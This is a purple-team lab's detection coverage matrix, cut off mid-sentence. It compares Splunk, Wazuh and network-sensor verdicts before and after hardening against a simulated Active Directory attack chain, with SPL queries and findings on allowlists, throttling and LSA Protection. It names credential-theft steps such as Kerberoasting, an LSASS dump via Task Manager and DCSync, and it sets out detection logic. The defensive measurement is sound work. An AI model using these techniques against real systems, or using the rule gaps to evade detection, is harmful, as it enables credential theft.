# v4 Coverage Matrix - before/after detection verdicts

The artefact v4 exists to produce. One column per state of the estate: the un-hardened
before-run, one per hardening bundle, and the full after-run. Built incrementally as each
measurement happens, never written at the end - a before/after table assembled afterwards
proves nothing, which is the whole argument of [the v4 plan](README.md).

**Every cell carries the SPL that produced it and the raw result.** A verdict without the query
behind it cannot be checked by a reader or by me, and this lab has already recorded two cells
that were reasoned about rather than run and turned out wrong. The cost of the extra lines is
the point of them.

## Marks

| Mark | Meaning |
| ---- | ------- |
| **M** | Measured - the phase ran against this state and the result was recorded |
| **→** | Carried forward; not re-measured against this state |
| **✓ fires** | The shipped rule returns at least one row for the attack |
| **✗ silent** | The attack ran and the shipped rule returns nothing |
| **N/E** | Not executable - the phase was not run, so there is no verdict to give |
| **⊘ blocked** | A control prevented the attack, and the prevention left **no telemetry to detect** |

`⊘ blocked` was added on 9 November, forced by the first hardening measurement that produced it,
and it exists because the other three marks cannot express a hardening success. See
[the bundle 2 measurement](#bundle-2-measured-9-nov-2026---lsa-protection-blocks-the-attack-and-erases-the-evidence):
after LSA Protection, a credential dump fails and Sysmon records nothing that differs from idle
polling. Written as `✗ silent` that reads as a detection regression; written as `N/E` it claims
the phase was not run. **It is neither - the attack ran and lost**, and a before/after table with
no mark for that will score every effective control as a coverage loss.

`✗ silent` and `N/E` are kept apart deliberately. Silent is a finding about the rule; N/E is a
gap in the run. Collapsing them would let an unrun phase read as a working detection.

**How a verdict is obtained.** By re-running the shipped search verbatim over a window that
contains the attack - not by reading triggered-alert history. ~~Two~~ **Three** of the fifteen
attack-facing searches ship with `enableSched = 0` and never run on a schedule at all (`#12` Verify
Account Lockout, `#13` RC4 Anomaly, `#15` Large Outbound Transfer - corrected 3 Dec 2026), so for
those an absent alert carries no information. Where the search as run differs from `savedsearches.conf` in any
way, the difference is stated in the cell.
(All three have been scheduled since [28 December 2026](#change-window-28-december-2026), after the last run.)

That rule is strict on purpose, because a near-miss version of a search answers a different
question. This column has now produced five instances of it (corrected 5 Dec 2026; previously said
"four", the table and the enumeration below it already counted five), across two independent passes,
and they are worth listing together because the shape repeats:

| Where | The mistake | What it would have claimed |
| ----- | ----------- | -------------------------- |
| `#2` | the shipped OneDrive allowlist clause omitted | every OneDrive row as a finding |
| `#15` | a per-flow filter in place of the rule's 10-minute sum | a firing row read as "below threshold" |
| Suricata, exfil | grouped by `alert.signature`, null for `flow`/`http` | "Suricata is blind to the exfil" |
| `60104` noise floor | grouped by `targetUserName`, null for 744 of 764 events | the attack's own `4771`s read as the benign floor |
| fired-alert history | `\| rest /services/` instead of `/servicesNS/-/-/` | "the undocumented rule has never fired" - it fired 28 times |

The first two were caught by re-running verbatim, the third by its author, the fourth by the row
counts not adding up against an earlier timechart, the fifth by an audit-log query asked for a
different reason. **The fourth is the instructive case**,
because an empty result makes a reader suspicious and a *partial* one does not - it came back
with twenty plausible rows and nothing about it looked wrong. Had the hourly totals not already
been on record, the estate's benign audit-failure floor would have been written down as failed
Kerberos authentication, which is exactly backwards: those twenty rows were the attack.

So: **an empty result is a claim about a query until a control proves it is a claim about the
world - and a partial result is the same claim wearing better clothes.**

**Which version of the rules this column was measured against.** A verdict is only meaningful
against a named rule text, and in this lab the repo and the running instance are not the same
thing: the Splunk host has no outbound internet, so
[the app is deployed there by hand](../detections/README.md) rather than pulled. (28 December 2026: it does have it now, a
connection from it to `smtp.gmail.com` on port 587 opens. The app is still deployed by hand.) The timeline
that applies to every cell above:

| When | What changed |
| ---- | ------------ |
| 31 Oct | `renderXml=1` on all three Windows hosts - Sysmon `source` moves `WinEventLog:` → `XmlWinEventLog:` |
| 3 Nov | `485811a` adds the C2 OneDrive allowlist, the `tstark` etype allowlist, the telemetry exclusions and the IPv6 branch on Large Outbound |
| 3 Nov | that package deployed to the live Splunk instance; `\| rest` reads back 18 searches, 15 scheduled |
| 6 Nov | this column measured |

So every cell here was measured against the post-3-November rule text, allowlists included -
which is why `#4`'s allowlist could be observed not suppressing the attack, and why `#2`'s
OneDrive allowlist was in force and still had a gap. A measurement taken against the pre-`485811a`
text would be answering a different question and is not comparable to these.

The distinction that matters more than the version is **deployed search versus ad-hoc SPL.**
Every cell above was run as ad-hoc SPL copied from `savedsearches.conf` at `HEAD`, not by
triggering the deployed saved search, and the two can diverge if the host's app is behind the
repo. They are not known to diverge here, and that was checked rather than assumed: the 3 November
deployment packaged `485811a`, and `git diff 485811a..HEAD` on `savedsearches.conf` returns three
changed lines, all of them `description =` text about what the 20 October screenshots preserve.
No `search =` line differs, so the query text run ad-hoc at `HEAD` is the query text deployed on
the host. A first draft of this paragraph claimed the file had not changed at all, which the diff
contradicted - the claim that survives is narrower and is the one that matters.

**Clock.** Splunk `_time` is CET and equals the time the attack happened, which two independent
checks fix: the IPv4 exfil's own server response carries `Date: 16:27:16 GMT` against a Splunk
`_time` of `17:27:09`, exactly +1h, and the `4740` lockout at `_time 11:32:05` matches the second
`kerbrute bruteuser` reported the account locked. The `+1h` discrepancy noted during the benign
baseline is in the DC's rendering inside the event body, not in `_time`; timestamps in this
matrix need no adjustment.

## Consolidated verdicts - before, step 7, step 9 side by side

This table is an **index, not a new measurement.** Every cell transcribes a verdict that one of the
dated sections below already produced by running the shipped search verbatim; it makes no claim those
sections do not, and where a cell needs a number or a caveat it is in the section named in that row's
phase. It exists because the artefact v4 promised is a before/after view, and the measurements that
feed it are now spread across three runs and forty sections.

Three states: **before** (un-hardened, 6 Nov 2026), **step 7** (hardened, 4 Dec 2026), **step 9**
(hardened with steady internet, IPv4-only, 25-26 Dec 2026). Step 9 was scoped to phases 8 to 12 only,
so phases 1 to 7 read `N/E` in its column by scope, not by failure. Marks are as defined above.

| Phase | Rule / control | Before (6 Nov) | Step 7 (4 Dec) | Step 9 (25-26 Dec) |
| ----- | -------------- | -------------- | -------------- | ------------------ |
| 1 recon | `#11` Kerbrute User Enum | ✗ silent (structural - DC writes no `0x6`) | ✗ silent (structural) | N/E |
| 2 spray | `#5` Password Spray | ✗ silent (one account below threshold) | ✗ silent (below threshold) | N/E |
| 2 spray | `#6` Spray Success | ✓ fires (+ 1 FP) | ✓ fires | N/E |
| 2c lockout | `#12` Verify Account Lockout | ✓ fires (output unusable) | ✓ fires (output unusable) | N/E |
| 3 LOLBin | `#1` LOLBin Execution | N/E (never executed) | N/E | N/E |
| 4a roast | `#3` Kerberoast RC4 | ✗ silent (by design) | ✗ silent (by design) | N/E |
| 4a roast | `#4` Kerberoast User-SPN | ✓ fires | ✓ fires | N/E |
| 4a roast | `#13` RC4 Anomaly | ✗ silent (read the wrong message type) | ✗ silent (RC4 refused, none issued) | N/E |
| 5 C2 | `#2` Beacon from user-writable path | ✓ fires (SPIDERMAN, [on reconnects only](#both-c2-rules-fired-on-reconnects-and-neither-saw-a-session)) | ✓ fires (SPIDERMAN, on reconnects only) | N/E |
| 5 C2 | `#14` Sliver C2 Beacon by JA4 | ✓ fires (1 of 2 hosts, on reconnects only) | fires, 1 of 2 (on reconnects only; threshold slipped) | N/E |
| 6 PtT | no Splunk rule | no coverage, nothing alerts | no coverage | N/E |
| 7 WinRM | Sigma only, not deployed | logic matches 6 of 7, no Splunk alert | logic matches, not deployed | N/E |
| 7 WinRM | Wazuh `92110`, built in | [✓ fires, level 4](#winrm-was-alerted-on-in-both-runs-at-level-4) | ✓ fires, level 4 | N/E |
| 8 LSASS | `#10` LSASS Access | ✓ fires (THEPUNISHER, pre-PPL) | THEPUNISHER ⊘ blocked (RunAsPPL) · SPIDERMAN ✗ silent (no priv) | THEPUNISHER ⊘ blocked · SPIDERMAN ✗ silent |
| 9b SAM dump | `#7` SAM Hive Dump | N/E (not run 6 Nov) | ✓ fires | ✓ fires |
| 9c DCSync | `#8` DCSync from non-DC | N/E (not run, and [the rule could not have matched](#8-could-not-have-matched-even-with-its-input)) | N/E | N/E |
| 10 persistence | `#9` Scheduled Task | ✓ fires (1 of 1) | ✓ fires (1 of 1) | ✓ fires (1 of 1) |
| 11 SMB exfil | host firewall SMB block | no such control in the un-hardened estate (see note) | blocks the attempt | blocks, same packet signature |
| 11 SMB exfil | `#15` Large Outbound | (measured with phase 12, see note) | ✗ silent (correct - blocked before data leaves) | ✗ silent (correct) |
| 12 C2 exfil | `#15` Large Outbound | ✓ fires (before-run exfils, 14.3 MB IPv4 + 66.8 MB IPv6 - see note) | ✓ fires (25 of 25 buckets) | ✓ fires (1 bucket, 14.35 MB) |

**The one before/after reversal is phase 8.** `#10` fired in the before run because SharpKatz read
LSASS on an un-hardened THEPUNISHER; after bundle 2 the same assembly is stopped by `RunAsPPL` before
it reaches `OpenProcess`, and the stop leaves no telemetry (`⊘ blocked`), while on SPIDERMAN the
attack never clears the privilege gap (`✗ silent`, structural). Every other detection cell holds its
verdict across all three runs it was measured in.

**Phase 11 changed meaning between the before run and step 7, and the table reflects that.** The
[phase register](#phase-register---what-this-matrixs-phase-numbers-actually-point-at) recorded phases
11 and 12 in the before run as "two exfil transfers", both measured together under
[`#15`](#15---large-outbound-transfer-phases-11-and-12--fires-on-both-exfils-plus-one-false-positive)
(the 14.3 MB IPv4 and 66.8 MB IPv6 rows). The un-hardened estate had no host firewall SMB block, so
there was nothing for a phase-11 "SMB attempt" to be blocked by. The SMB-attempt framing of phase 11
is a step-7 refinement, introduced once the block existed to measure against; its before cell is
blank for that reason, not because a measurement is missing.

**The other three layers are not in this table.** Wazuh, Suricata and Zeek were measured for the
before run and step 7 (their sections carry those verdicts), but step 9 did not re-check them, so a
step-9 column for them would be `N/E` across the board and would say nothing. (Two Wazuh rules were read
for step 9 [on 26 December](#wazuh-in-step-9-two-rules), and the phase 7 row above is the one Wazuh rule
listed here, because no Splunk search covers that phase.) Where a non-Splunk layer
is the only one that sees an attack - phase 1's Zeek `KDC_ERR_C_PRINCIPAL_UNKNOWN`, phase 11's Zeek
`S0` flows - that is in the phase's own section.

**The table is the three runs, and stops there.** On 28 December, after the last of them, the held rules were deployed:
the WinRM row has a Splunk search now, `#2` no longer needs a reconnecting implant, and `#8` has its input and a search
that can read it. No attack has been run since, so no cell above changes. See [the change window](#change-window-28-december-2026).

**Why the `N/E` cells are empty.** Phase 3 was never run in v4. 9b was left out of the first run and run in the other
two. 9c had failed in v2, and repairing it in the middle would have changed the estate between the columns. The
reasoning is with [the first column](#before-run---un-hardened-baseline-6-nov-2026). Step 9 was scoped to phases 8 to 12.

## Before-run - un-hardened baseline, 6 Nov 2026

Chain executed 6 November, roughly 11:03 to 17:06 CET. Fifteen attack-facing searches; the
three pipeline-health searches are not detection cells and are not listed.

| # | Rule | Phase | Before | Mark |
| - | ---- | ----- | ------ | ---- |
| 1 | LOLBin Execution (CIM tstats) | 3 | N/E | - |
| 2 | C2 Beacon from User-Writable Path | 5b | **✓ fires (SPIDERMAN; THEPUNISHER below threshold) - and one allowlist gap** | M |
| 3 | Kerberoasting RC4 Service Ticket | 4a | **✗ silent - by design, the roast was AES** | M |
| 4 | Kerberoasting User-SPN (etype-agnostic) | 4a | **✓ fires** | M |
| 5 | Password Spray (multi-user from one source) | 2 | **✗ silent - one account below threshold** | M |
| 6 | Spray Success (4771 then 4768 same source) | 2 | **✓ fires - and one false positive** | M |
| 7 | SAM Hive Dump via reg save | 9b | N/E | - |
| 8 | DCSync from non-DC | 9c | N/E - **and its input does not exist**, see below | - |
| 9 | Scheduled Task Persistence | 10 | **✓ fires - 1 of 1, no false positives** | M |
| 10 | LSASS Access (credential theft mask) | 8 | **✓ fires** | M |
| 11 | Kerbrute User Enumeration (4768 error 0x6) | 1 | **✗ silent - structural** | M |
| 12 | Verify Account Lockout (post FGPP) | 2 | **✓ fires, output unusable** | M |
| 13 | RC4 Anomaly (post AES enforcement) | 4a | **✗ silent - nothing to anomaly on yet** | M |
| 14 | Sliver C2 Beacon by JA4 Fingerprint | 5a | **✓ fires on one of two hosts** | M |
| 15 | Large Outbound Transfer | 11, 12 | **✓ fires on both exfils - and ~~one false positive~~** on a third row, [Defender uploading the implant](#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft) (28 Dec 2026) | M |

Two phases ran and have **no Splunk row at all**, because no Splunk search covers them. Both are
measured below:

| Phase | Shipped coverage | Before |
| ----- | ---------------- | ------ |
| 6 - Pass-the-Ticket | **none, in any layer** | attack confirmed; nothing alerts |
| 7 - WinRM lateral movement | Sigma only, [`v3_ndr.yml`](../detections/sigma/v3_ndr.yml) | logic matches 6 of 7 connections; **not deployed, nothing alerts** in Splunk ([Wazuh did](#winrm-was-alerted-on-in-both-runs-at-level-4)) |

**Phase 7's wording was corrected.** An earlier version of this table read "✓ fires on 6 of 7
connections", which is wrong in a way worth keeping visible. The WinRM rule is Sigma - portable
rule content - with no corresponding saved search in the Splunk app, and
[the week's alert history](#the-alert-history-which-this-column-should-have-read-first) contains
no WinRM entry. What was measured is the rule's logic matching the data, by translating it to SPL
by hand. ~~Nothing on this estate would have alerted.~~ Those two readings look identical in a
coverage table and are not the same thing. (Corrected 26 December 2026: Wazuh's own `92110`
[alerted on it at level 4](#winrm-was-alerted-on-in-both-runs-at-level-4).)

**The column is complete: twelve measured, three N/E.** ~~Seven fire, five are silent.~~ Eight fire, four are silent.

The split that matters is not fires-versus-silent. It is that **four of the ~~seven~~ eight that fire are
defective in ways a tick in this column would hide**:

| Rule | Fires on the attack, and also... |
| ---- | ------------------------------ |
| `#6` Spray Success | benign clock skew, ninety minutes before the chain |
| `#12` Verify Account Lockout | cannot say which account was locked - both output columns empty |
| `#2` C2 Beacon | `OneDrive\Update\OneDriveSetup.exe`, an allowlist gap |
| `#15` Large Outbound | 12.5 MB ~~of ordinary Microsoft HTTPS~~ to one Microsoft address, on a placeholder threshold. (28 Dec 2026: [it was Defender uploading the implant](#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft)) |

Of the five silent, three are silent for reasons that are correct or by design (`#3`, `#11`,
`#13`), one is silent by a single account (`#5`), and **none are silent because the rule is
wrong.** That is the opposite of the v3 result, where rules failed by being wrong; here they
fail by being imprecise, which is harder to see and is why every cell carries its query.

> **Corrected 28 December 2026.** The table above has eight rows that fire (`#2`, `#4`, `#6`, `#9`, `#10`, `#12`, `#14`,
> `#15`) and four that are silent (`#3`, `#5`, `#11`, `#13`). This section counted seven and five. And one of the
> four was silent because the rule was wrong: until 10 November `#13`
> [read the wrong message type](investigations/CASE-03-rc4-wrong-message-type.md). The other three are silent for the reasons given.

**This table is Splunk alone, and one of its verdicts does not survive that.** `#5` reads
`✗ silent`, which is true of the rule and false as a statement about the estate: Wazuh detects
that spray. [The other three layers](#the-other-three-layers-measured-6-nov-2026) are measured
below for the phases this pass covered, and they also close `#11` as a four-layer gap rather than
a two-layer one. Read the two tables together; either alone misleads in a different direction.

Three cells are N/E by decision rather than by accident. A phase runs in the before-run only if
a shipped rule measures it **and** the after-run will run it too; dropping a phase from one
column alone would make the comparison asymmetric, so it is dropped from both. Phases 3 and 9b
were not executed. Phase 9c was attempted in an earlier run and failed at RPC 1825, and
repairing it mid-measurement would change the estate between columns.

> **Measured, 9 Nov 2026 - `#8`'s input has never existed, which is a second and independent
> reason that cell is empty.** The rule was recorded as `N/E` because the attack failed at
> RPC 1825. Checking the audit configuration before bundle 1 turned up the other half.
>
> `Purple - DCSync from non-DC` reads `EventCode=4662` and requires `Properties` to contain one
> of three replication control-access GUIDs. Those are written by the **Directory Service Access**
> subcategory, and `auditpol /get /category:*` shows it **disabled on all three hosts**.
>
> `4662` events do exist - 887 on HYDRA-DC, 512 on SPIDERMAN, 254 on THEPUNISHER over seven days,
> the most recent minutes old. None of them is the right kind:
>
> | Host | With a replication GUID | Object types actually seen |
> | ---- | ----------------------- | -------------------------- |
> | HYDRA-DC | **0** | `WMI Namespace` |
> | SPIDERMAN | **0** | `WMI Namespace`, `SecretObject` |
> | THEPUNISHER | **0** | `WMI Namespace`, `SecretObject` |
>
> WMI object access and LSA secret access - monitoring-agent traffic, the same class of
> background noise as the `4674` floor in `#5`. The rule's filter can never match them.
>
> **So this is a high-fidelity rule, scheduled, enabled, marked "always investigate", whose input
> stream has been empty for its whole life** - the v3 Wazuh pattern a third time, found a third
> way. And the benign baseline's row for it reads `0 alerts | 778 × 4662 | threshold measured`,
> which is the trap: 778 is a real count of a real event code and it looked like the benign volume
> the rule sits on. It is not the rule's input. **A measured number that looks like coverage and
> is not** - exactly the failure mode catalogued in the method section above, this time from an
> event-content mismatch rather than a query mistake.
>
> **This gives bundle 1 the only concrete capability change in it.** Enabling
> `Directory Service Access` with a SACL on the domain naming context is what makes `#8`'s input
> exist for the first time. The cell stays `N/E` afterwards - the attack still fails at RPC 1825 -
> but it moves from *"untestable because nothing is logged"* to *"untestable because the attack
> does not work"*, and those are different gaps with different fixes.

## The alert history, which this column should have read first

Every cell above was measured by re-running a search. That was the right method and it was not
the only one available: the scheduled rules track their own triggered alerts, and nobody had
looked.

```spl
index=_audit action=alert_fired earliest=-7d latest=now
| stats count min(_time) as first max(_time) as last by ss_name
| sort -count
```

| `ss_name` | fired | first | last |
| --------- | ----- | ----- | ---- |
| **`Kerberoasting Detection - TGS Source Anomaly`** | **28** | 31 Oct 14:00 | 7 Nov 01:00 |
| `Purple - Spray Success` | **2** | 6 Nov 09:40 | 6 Nov 11:40 |
| `Purple - C2 Beacon from User-Writable Path` | 1 | 6 Nov 12:10 | - |
| `Purple - Kerberoasting User-SPN Ticket` | 1 | 6 Nov 11:50 | - |
| `Purple - LSASS Access` | 1 | 6 Nov 17:10 | - |
| `Purple - Scheduled Task Persistence` | 1 | 6 Nov 17:20 | - |
| `Purple - Sliver C2 Beacon by JA4 Fingerprint` | 1 | 6 Nov 12:10 | - |
| `Purple - Wazuh Sensor Health` | 1 | 6 Nov 09:08 | - |

**It confirms the column independently.** Five attack cells recorded as `✓ fires` have a triggered
alert in the next scheduling cycle after the attack: the roast at 11:48 and `#4` at 11:50, the
beacon window 12:04-12:09 and both C2 rules at 12:10, the LSASS read at 17:06 and `#10` at 17:10,
the task at 17:19 and `#9` at 17:20. Nothing contradicts a verdict reached by re-running, which
is worth having - the two methods could have disagreed and did not. `Purple - Wazuh Sensor Health`
firing once at 09:08 is the estate coming up, which is correct behaviour for it.

**`Purple - Spray Success` fired twice, and the second one is the false positive.** 11:40 is the
attack. **09:40 is the clock-skew row** recorded in `#6` - SPIDERMAN, `0x25` failures plus
successful TGTs inside ten minutes. So that false positive is not a shape the rule *could*
mistake, which is how `#6` describes it. **It was delivered.** This estate sent an analyst a spray
alert for ordinary authentication that failed on time drift.

**And the loudest rule on this instance is not in this repository.**
`Kerberoasting Detection - TGS Source Anomaly` fired 28 times in seven days - more than every
documented rule combined, which managed eight. It is owned by `admin` and shared `user`, so it
lives in a private namespace and appears in no inventory taken from the admin account. It is not
in `purple_lab`, not in `savedsearches.conf`, and not in this matrix.

### The undocumented rule, measured

```
index=* EventCode=4769
| eval src=replace(Client_Address, "::ffff:", "")
| where NOT match(Service_Name, "\$$") AND Service_Name!="krbtgt" AND src!="::1"
| lookup userhost Account_Name OUTPUT expected_ip
| lookup enc_types enc_code AS Ticket_Encryption_Type OUTPUT enc_name, risk
| eval anomaly=if(isnull(expected_ip), "NOT IN LOOKUP", if(src!=expected_ip, "HIGH", "OK"))
| where anomaly!="OK"
```

Hourly, enabled, `alert_threshold = 0` with `greater than` so any row fires, `alert.track` on,
`actions` empty.

**Its approach is better than `#4`'s in one real way.** `#4` carries its allowlist in the search
text as a hard-coded principal, SPN and two addresses. This one uses a lookup mapping accounts to
expected source hosts, so it generalises past three users and needs no edit to add one. That is
arguably the design `#4` should have had.

**And three properties together make it worse than no rule.** The `NOT IN LOOKUP` branch fires on
every account the table does not cover, so its alert volume is a function of a lookup's
completeness rather than of anything an attacker did. The threshold of zero means one row
triggers. And `actions` is empty, so twenty-eight firings went into a list and notified nobody.

That is the v3 Wazuh pattern exactly - *it loaded, reported as coverage, and was discarded* - with
the difference that this one has a measurable history, and the history says it has been firing
every few hours for a week while being invisible to every inventory.

**Two dependencies outside version control.** It needs the `userhost` and `enc_types` lookups,
which exist on the instance and nowhere in this repository. Transcribed into the app it would not
run, and nothing in the repo records that those tables are part of this estate's detection logic.

### What else is on the instance

```spl
| rest /servicesNS/-/-/saved/searches splunk_server=local
| search eai:acl.app="search" NOT eai:acl.owner="nobody"
| table title eai:acl.owner eai:acl.sharing disabled is_scheduled cron_schedule
```

Twenty-three saved searches outside `purple_lab`, named like detections -
`LSASS Access - notepad.exe injection`, `C2 Injection - Sliver notepad.exe`,
`Sliver C2 - JA4 Fingerprint Detection`, `V3 - Kerberoasting SQLService` among them. Their state:

| State | Count | Effect |
| ----- | ----- | ------ |
| enabled **and** scheduled | **1** | runs - the rule above |
| scheduled but `disabled=1` | 6 | never runs |
| enabled but `is_scheduled=0` | 16 | saved queries, not detections |

**An inventory that counted titles would report 38 detections where 16 run.** Twenty-two are
inert and several duplicate shipped rules by name, which is the trap: the names are the names of
real detections, and reading the list tells you nothing about whether anything fires.

**This resolves a worry rather than creating one.** `LSASS Access - notepad.exe injection` and
`C2 Injection - Sliver notepad.exe` match what `#10` measured exactly, and had either been
scheduled, a cell recorded as "fires via `#10`" could have been firing from somewhere
undocumented. Neither is scheduled. The cells stand.

**What does not stand is this matrix's scope sentence.** It was built from the shipped app, and
"the fifteen attack-facing searches" is true of `purple_lab` and false of the estate. Sixteen
scheduled detections run here, one of them undocumented and by far the noisiest.

### And the same trap caught this measurement

`| rest /services/alerts/fired_alerts` returned **zero rows** for the undocumented rule while
`_audit` showed twenty-eight firings. `/services/` resolves in the current user's namespace and
the rule is in another user's private one. The `/servicesNS/-/-/` form used for `saved/searches`
above was the correct one and was not used here.

This is the [v3 `| rest` finding](../detections/README.md) - *an inventory that changes with the
login is not an inventory* - reproduced a third time, during the investigation of itself, by
someone who had just written it down. The lesson is not that the trap exists. It is that knowing
about it does not prevent walking into it, which is the argument for controls rather than care.

**Re-run with the namespace wildcard, the two counters reconcile:**

| Source | Kerberoasting rule | `purple_lab` rules | Total |
| ------ | ------------------ | ------------------ | ----- |
| `_audit action=alert_fired`, 7 days | 28 | 8 | 36 |
| `/servicesNS/-/-/alerts/fired_alerts` | 9 | 8 | 17 |

The gap is retention, not disagreement: `fired_alerts` lists triggered alerts that have not yet
expired, `_audit` logs the event. The eight `purple_lab` firings are all from 6 November and all
still listed; nineteen of the Kerberoasting rule's twenty-eight have aged out, which is itself a
measure of how long it has been firing.

**And one row in that endpoint nearly became a sixth bad reading.** It returns an entry with
`title` of `-`, no owner, no app, and `triggered_alert_count = 17` - the largest number in the
table. It is the aggregate, not an unnamed rule: `9 + 2 + (6 × 1) = 17`. The arithmetic is what
established that, and without it "a nameless rule fired seventeen times" would have been the
natural reading of a row that looks exactly like the others.

## Control re-run after bundle 1, 9 Nov 2026 - and a rule that matches without firing

Bundle 1 was applied and two phases re-run against it as a procedural control. The reasoning for
doing that is in [the plan](README.md): audit policy moves no verdict, so any cell that moves
indicts the measurement procedure rather than the estate.

Inputs were identical - the same 58-name wordlist and the same 7-account spray list, both
recovered from the attacker host and line-counted before use.

| | 6 Nov | 9 Nov, post-bundle |
| --- | ----- | ------------------ |
| Enum: rule rows | 0 | **0** |
| Enum: `4768` result codes | `0x0` only | **`0x0` only** |
| Enum: Zeek unknown principals | 57 | **57** |
| Spray: rule rows | 0 | **0** |
| Spray: `0x18` accounts from `.133` | 4 | **3** |
| Spray: `0x18` events | 14 | **6** |
| Spray: Zeek distinct principals | 8 | **7** |

**The enum reproduces exactly. The spray reproduces with a predicted difference, and the
arithmetic closes.** Today's run omitted the `bruteuser` attack against `tstark` that followed
the spray by 4.5 seconds on 6 November. Remove it and the numbers fall out: 14 - 8 = 6 events,
4 - 1 = 3 accounts, 8 - 1 = 7 principals on the wire.

So [CASE-01](investigations/CASE-01-password-spray-undercount.md)'s central claim is confirmed by
independent re-measurement: **the fourth account was never the spray's.** Measured alone, the
spray yields three.

### Wazuh did not fire this time, and that reverses a conclusion

6 November: `60205` fired twice, at level 10, on 16 audit failures inside six seconds.
9 November: six audit failures, and **`60205` did not fire.** Its frequency threshold sits
somewhere between the two.

`CASE-01` and the layer table above both record that Wazuh detected this spray where the Splunk
rule did not, and present that as the phase being covered after all. **Measured in isolation, it
is not.** What Wazuh detected on 6 November was the spray *plus* `bruteuser` - the same adjacent
attack that inflated the Splunk account count. Strip it and the spray alone is detected by
nothing: Splunk needs five accounts and has three, Wazuh needs a bigger burst than six.

Both layers were credited with a coverage they only had because two attacks landed in the same
few seconds. That is the control re-run earning its cost.

### `#6` matched, and no alert was delivered

The sharper finding. `Purple - Spray Success` returns a row for today's spray when run by hand -
`192.168.182.133`, four accounts, `eventcount=7`, at 16:34:47. The scheduled search ran twice
afterwards and succeeded both times. No alert appears in the audit log.

The scheduler says why, in one line:

```
result_count=1, alert_actions="", suppressed=1, fired=0, skipped=1
```

**Matched, throttled, never delivered - and no action configured even if it had been.**

**What armed the throttle is the finding, and it is not what it first looked like.** This rule's
last recorded firing was 6 November at 11:40 - three days earlier, well past a 24-hour
suppression period. So something fired it again, and the audit log has it at **14:50:46 today**:
two hours *before* the spray, on an estate reverted to a clean snapshot an hour earlier, with no
attack in between.

The search ID resolves it. That execution carries `..._at_1794013200_...`, a scheduled slot of
**7 November 02:00**, and because the alert fired its dispatch artifact survives - so what it
returned can be read back with `| loadjob` rather than reconstructed. Both rows are dated
**6 November**: the before-run's spray at 11:32, and the clock-skew false positive at 09:29.

So the rule replayed a three-day-old window, delivered two stale alerts - one true positive, one
false - armed its 24-hour throttle, and the real spray two hours later was suppressed.
`Purple - LSASS Access` fired in the same millisecond off its own stale window.

**The cause is not established, and the setting that should prevent it is on.**
`realtime_schedule = 1` is the effective value from Splunk's system defaults, and under it the
scheduler should skip missed slots rather than execute them. That makes the finding worse rather
than better: a backfill that was switched on would be a configuration mistake with an obvious
fix, while this is behaviour the configuration says should not occur.

Written up as [CASE-09](investigations/CASE-09-a-stale-alert-suppressed-a-live-one.md).

**And a correction to this cell's first reading.** The throttle key is `Client_Address` while the
search's final line is `| table _time src Account_Name eventcount` - renamed to `src` by an
`eval`, so the key is empty and one global entry throttles every source rather than one per
attacker. That defect is real and still owed. **It is not the cause here:** the 6 November spray
and today's both came from `192.168.182.133`, so a correctly keyed throttle would have matched
and suppressed the live attack identically. Attributing it to the key would have been a tidy
wrong answer.

> **Withdrawn 28 December 2026: the key was never empty.** In the file the rule has had `alert.suppress.fields = src`
> since throttling was added on 3 November. `Client_Address` is the key of `#5`, the stanza above it. The alert history
> says the same: on 6 November the rule alerted for `.138` at 09:40 and for `.133` at 11:40, and one global entry
> would have muted the second. What the instance had loaded on 9 November was not read. The cause named above stands.

**What this does to the column.** The matrix's verdicts are all obtained by re-running the
shipped search, which is [stated as the method](#marks) and remains correct: `#6`'s search
matches, today and on 6 November. What is weaker than written is
[CASE-07](investigations/CASE-07-the-loudest-rule-is-not-in-the-repo.md)'s section arguing that
the alert history independently confirms this column. It confirmed one instance. The same rule,
on the same shape of data, delivered nothing today.

So the honest reading of `#6` is **the search fires and the alert does not**, which is a third
variety of the pattern this column keeps finding - after a rule that fires and notifies nobody,
and content that exists and is not deployed.

## Bundle 2, measured 9 Nov 2026 - LSA Protection blocks the attack and erases the evidence

`RunAsPPL = 1` was applied to **THEPUNISHER only**, deliberately, so that the protected and
unprotected hosts form a pair. After reboot, `wininit` confirms it:
*"LSASS.exe was started as a protected process with level: 4."*

The same action was then performed on both hosts: Task Manager's built-in **Create dump file**
against `lsass.exe`, run elevated.

| Host | LSA Protection | Result | Sysmon `EventCode=10` from `taskmgr.exe` |
| ---- | -------------- | ------ | ----------------------------------------- |
| SPIDERMAN | off | **dump succeeded**, `lsass.DMP` written | `0x1fffff` ×2, plus normal polling |
| THEPUNISHER | **on** | *"The operation could not be completed. Access is denied."* | **`0x1000` only**, 95 events - nothing else |

**The control works and the evidence disappears with it.** On the protected host there is no
event carrying a dump-capable mask - not a lower one, not a denied one, nothing. All that remains
is the `0x1000` polling Task Manager performs constantly whether anyone attacks or not.

So after this bundle, `#10` has nothing to fire on, and **its silence is indistinguishable from
an estate where nobody tried.** That is the risk
[the plan named on 7 November](README.md) - *"the attack fails on the protected host; the risk is
that it also goes silent"* - confirmed in its sharpest form: not a mask outside the rule's list,
but no event at all.

### What bundle 2 actually changed

Measured before applying anything, which is the discipline bundle 1 established and which saved
most of the work again. Of six controls in the plan, **three were already in place and one was
deferred:**

| Control | Before | After | Cell |
| ------- | ------ | ----- | ---- |
| `RunAsPPL` | absent, all three hosts | **`1` on THEPUNISHER only** | `#10` → `⊘ blocked` |
| `UseLogonCredential` (WDigest) | absent - modern default is already off | `0`, explicit, all three | none |
| `LmCompatibilityLevel` | absent - default `3` | `5`, all three | none - the chain is Kerberos, and [HUNT-01](hunts/HUNT-01-spray-without-the-4771-count.md) measured zero `4625` |
| `NoLMHash` | **already `1`** | unchanged | - |
| `RestrictAnonymousSAM` | **already `1`** | unchanged | - |
| Protected Users | empty | **deliberately left empty** | deferred - see below |

**Protected Users was deferred on purpose, and the reason is attribution.** Members of that group
cannot use RC4 Kerberos. Adding `SQLService` or `fcastle` would therefore break the
Pass-the-Ticket - which is **bundle 4's clearest prediction**. Done here, bundle 4 loses its best
measurement and a broken PtT after bundle 2 could not be attributed to either control. It goes
with bundle 4 or not at all.

**The one-endpoint split is verified rather than assumed**, because the `⊘ blocked` mark depends
on it: `RunAsPPL` reads `1` on THEPUNISHER and is absent on SPIDERMAN and HYDRA-DC. If it had
spread, the unprotected half of the pair would be gone and the bundle's only measurement with it.

### Which is why this column needed a new mark

Three marks existed: fires, silent, not executable. None of them says *the attack ran and the
control beat it*. Recording this cell as `✗ silent` would read as a detection regression caused
